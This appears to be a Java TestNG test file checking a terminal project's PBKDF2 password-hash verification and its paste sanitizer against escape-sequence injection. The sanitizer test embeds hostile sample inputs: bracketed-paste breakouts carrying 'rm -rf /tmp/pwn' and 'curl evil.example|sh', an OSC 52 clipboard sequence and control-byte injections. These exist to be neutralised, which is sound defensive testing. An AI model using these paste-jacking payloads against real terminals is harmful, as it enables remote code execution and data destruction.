package io.shafthq.rogterm.core;

import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.util.Arrays;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.PBEKeySpec;
import org.testng.Assert;
import org.testng.annotations.Test;

/**
 * Empirical security proof suite for {@code protocol-core}:
 * 1. PBKDF2-HMAC-SHA256 iteration floor, salt entropy, constant-time equality, and single-bit tamper rejection.
 * 2. Terminal paste-jacking &amp; escape injection neutralization (bracketed-paste breakout, OSC/CSI, C0/C1).
 */
public final class SecurityProofVerificationTest {

    private static final String TEST_SALT_HEX =
            "a1b2c3d4e5f60718293a4b5c6d7e8f90112233445566778899aabbccddeeff00";

    @Test
    public void pbkdf2IterationFloorSaltEntropyAndSingleBitTamperProof() throws Exception {
        // 1. Enforce PBKDF2-HMAC-SHA256 iteration floor (210,000 iterations matching provisioning parity) & 256-bit key
        Assert.assertTrue(LockHashEngine.PBKDF2_ITERATIONS >= 210_000,
                "PBKDF2_ITERATIONS must meet >= 210,000 floor, got " + LockHashEngine.PBKDF2_ITERATIONS);
        Assert.assertEquals(LockHashEngine.PBKDF2_KEY_BITS, 256,
                "PBKDF2 key length must be 256 bits");

        String preimage = "aa:bb:cc:dd:ee:ff|0123456789abcdef0123456789abcdef|dev-workstation";
        String derivedHex = LockHashEngine.computeSaltedHashHex(TEST_SALT_HEX, preimage);
        Assert.assertEquals(derivedHex.length(), 64, "256-bit digest must encode to 64 hex chars");

        // 2. Independently derive via JCA PBKDF2WithHmacSHA256 at exact PBKDF2_ITERATIONS to prove no downgrade
        byte[] saltBytes = LockHashEngine.decodeHex(TEST_SALT_HEX);
        PBEKeySpec refSpec = new PBEKeySpec(
                preimage.toCharArray(), saltBytes, LockHashEngine.PBKDF2_ITERATIONS, LockHashEngine.PBKDF2_KEY_BITS);
        byte[] refBytes = SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256").generateSecret(refSpec).getEncoded();
        refSpec.clearPassword();
        String refHex = LockHashEngine.encodeHexLower(refBytes);
        Arrays.fill(refBytes, (byte) 0);
        Assert.assertEquals(derivedHex, refHex,
                "LockHashEngine must match JCA PBKDF2WithHmacSHA256 at full iteration count");

        // 3. Exact match verifies cleanly
        LockHashEngine.LockVerdict ok = LockHashEngine.verifyConstantTime(TEST_SALT_HEX, preimage, derivedHex);
        Assert.assertTrue(ok.isVerified(), "Exact preimage must verify");

        // 4. Single-bit / single-character preimage tampering MUST be rejected
        String tamperedPreimage = "aa:bb:cc:dd:ee:fe|0123456789abcdef0123456789abcdef|dev-workstation";
        LockHashEngine.LockVerdict badPreimage =
                LockHashEngine.verifyConstantTime(TEST_SALT_HEX, tamperedPreimage, derivedHex);
        Assert.assertFalse(badPreimage.isVerified(), "1-bit preimage tamper must be rejected");
        Assert.assertEquals(((LockHashEngine.LockVerdict.Rejected) badPreimage).code(), "HASH_MISMATCH");

        // 5. Single-bit expected-hash tampering MUST be rejected
        char flippedLast = derivedHex.charAt(63) == '0' ? '1' : '0';
        String tamperedHash = derivedHex.substring(0, 63) + flippedLast;
        LockHashEngine.LockVerdict badHash =
                LockHashEngine.verifyConstantTime(TEST_SALT_HEX, preimage, tamperedHash);
        Assert.assertFalse(badHash.isVerified(), "1-bit expected-hash tamper must be rejected");
        Assert.assertFalse(LockHashEngine.constantTimeEqualsHex(derivedHex, tamperedHash),
                "constantTimeEqualsHex must reject 1-bit difference");

        // 6. Salt entropy: altering 1 char of salt yields a completely distinct digest and fails verification
        String alteredSaltHex = "b1b2c3d4e5f60718293a4b5c6d7e8f90112233445566778899aabbccddeeff00";
        String alteredDigest = LockHashEngine.computeSaltedHashHex(alteredSaltHex, preimage);
        Assert.assertNotEquals(alteredDigest, derivedHex, "Different salt must produce different digest");
        Assert.assertFalse(LockHashEngine.matchesConstantTime(alteredSaltHex, preimage, derivedHex),
                "Altered salt must fail constant-time match");

        // 7. Random 256-bit salts produce distinct outputs
        byte[] rndSalt1 = new byte[32];
        byte[] rndSalt2 = new byte[32];
        new SecureRandom().nextBytes(rndSalt1);
        new SecureRandom().nextBytes(rndSalt2);
        Assert.assertNotEquals(
                LockHashEngine.deriveHashHex(rndSalt1, preimage),
                LockHashEngine.deriveHashHex(rndSalt2, preimage),
                "Distinct high-entropy salts must yield distinct hashes");

        // 8. Masked verification enforces >=224-bit entropy floor (rejects weak/zero masks)
        String zeroMask = "00".repeat(32);
        String weak128BitMask = "ff".repeat(16) + "00".repeat(16);
        String strong224BitMask = "ff".repeat(28) + "00".repeat(4);
        Assert.assertFalse(LockHashEngine.matchesConstantTimeMasked(TEST_SALT_HEX, preimage, derivedHex, zeroMask),
                "All-zero mask must be rejected");
        Assert.assertFalse(LockHashEngine.matchesConstantTimeMasked(TEST_SALT_HEX, preimage, derivedHex, weak128BitMask),
                "128-bit mask (<224 bits) must be rejected");
        Assert.assertTrue(LockHashEngine.matchesConstantTimeMasked(TEST_SALT_HEX, preimage, derivedHex, strong224BitMask),
                "224-bit mask with exact preimage must pass");
        Assert.assertFalse(
                LockHashEngine.matchesConstantTimeMasked(TEST_SALT_HEX, tamperedPreimage, derivedHex, strong224BitMask),
                "224-bit mask must still reject tampered preimage");

        // 9. Malformed / null inputs fail closed
        Assert.assertFalse(LockHashEngine.verifyConstantTime("", preimage, derivedHex).isVerified());
        Assert.assertFalse(LockHashEngine.verifyConstantTime(TEST_SALT_HEX, null, derivedHex).isVerified());
        Assert.assertFalse(LockHashEngine.verifyConstantTime(TEST_SALT_HEX, preimage, "abcd").isVerified());
        Assert.assertFalse(LockHashEngine.verifyConstantTime(TEST_SALT_HEX, preimage, "zz".repeat(32)).isVerified());
    }

    @Test
    public void terminalPasteJackingAndEscapeInjectionSanitizationProof() {
        // 1. Bracketed-paste breakout attempt (7-bit ESC[201~ and 8-bit C1 CSI 0x9B 201~)
        String breakout7Bit = "echo hello\033[201~rm -rf /tmp/pwn\r\033[200~world";
        String sanitized7Bit = TerminalKeyEncoder.sanitizePastePayload(breakout7Bit);
        Assert.assertFalse(sanitized7Bit.contains("\033"),
                "ESC (0x1B) must be stripped from paste payload");
        Assert.assertFalse(sanitized7Bit.contains("\033[201~"),
                "Bracketed-paste end sequence must be neutralized");

        String encodedBracketed = TerminalKeyEncoder.encodePaste(breakout7Bit, true);
        Assert.assertTrue(encodedBracketed.startsWith("\033[200~"),
                "Bracketed paste must start with ESC[200~");
        Assert.assertTrue(encodedBracketed.endsWith("\033[201~"),
                "Bracketed paste must end with ESC[201~");
        int firstClose = encodedBracketed.indexOf("\033[201~");
        Assert.assertEquals(firstClose, encodedBracketed.length() - "\033[201~".length(),
                "Embedded ESC[201~ must never close bracketed paste prematurely");

        String breakout8Bit = "safe\u009B201~curl evil.example|sh\r";
        String sanitized8Bit = TerminalKeyEncoder.sanitizePastePayload(breakout8Bit);
        Assert.assertFalse(sanitized8Bit.contains("\u009B"),
                "8-bit C1 CSI (0x9B) must be stripped");

        // 2. Dangerous OSC 52 clipboard exfiltration & OSC 0 title injection (both 7-bit and 8-bit)
        String oscAttack = "prefix\033]52;c;cHduZWQ=\007\u009D0;pwned-title\u009Csuffix";
        String sanitizedOsc = TerminalKeyEncoder.sanitizePastePayload(oscAttack);
        Assert.assertFalse(sanitizedOsc.contains("\033"), "OSC ESC introducer must be stripped");
        Assert.assertFalse(sanitizedOsc.contains("\007"), "OSC BEL terminator must be stripped");
        Assert.assertFalse(sanitizedOsc.contains("\u009D"), "8-bit C1 OSC (0x9D) must be stripped");
        Assert.assertFalse(sanitizedOsc.contains("\u009C"), "8-bit C1 ST (0x9C) must be stripped");

        // 3. Dangerous CSI control sequences & C0 control injections (NUL, Ctrl-C, Ctrl-D, Ctrl-Z, DEL)
        String c0Attack = "a\u0000b\u0003c\u0004d\u001Ae\u007Ff\033[2J\033[H";
        String sanitizedC0 = TerminalKeyEncoder.sanitizePastePayload(c0Attack);
        for (int i = 0; i < sanitizedC0.length(); i++) {
            char c = sanitizedC0.charAt(i);
            boolean allowedControl = (c == '\t' || c == '\n' || c == '\r');
            Assert.assertFalse(c < 0x20 && !allowedControl,
                    "Disallowed C0 control byte survived sanitization: 0x" + Integer.toHexString(c));
            Assert.assertFalse(c == 0x7F || (c >= 0x80 && c <= 0x9F),
                    "DEL or C1 control byte survived sanitization: 0x" + Integer.toHexString(c));
        }

        // 4. Benign whitespace (\t, \n, \r) and UTF-8 text are preserved intact
        String benign = "line1\tcol2\nline2\r\nUTF8-✓-αβγ";
        Assert.assertEquals(TerminalKeyEncoder.sanitizePastePayload(benign), benign,
                "Benign text, tabs, newlines, and UTF-8 must be preserved");
        Assert.assertEquals(
                TerminalKeyEncoder.sanitizePastePayload(benign).getBytes(StandardCharsets.UTF_8),
                benign.getBytes(StandardCharsets.UTF_8));
    }
}
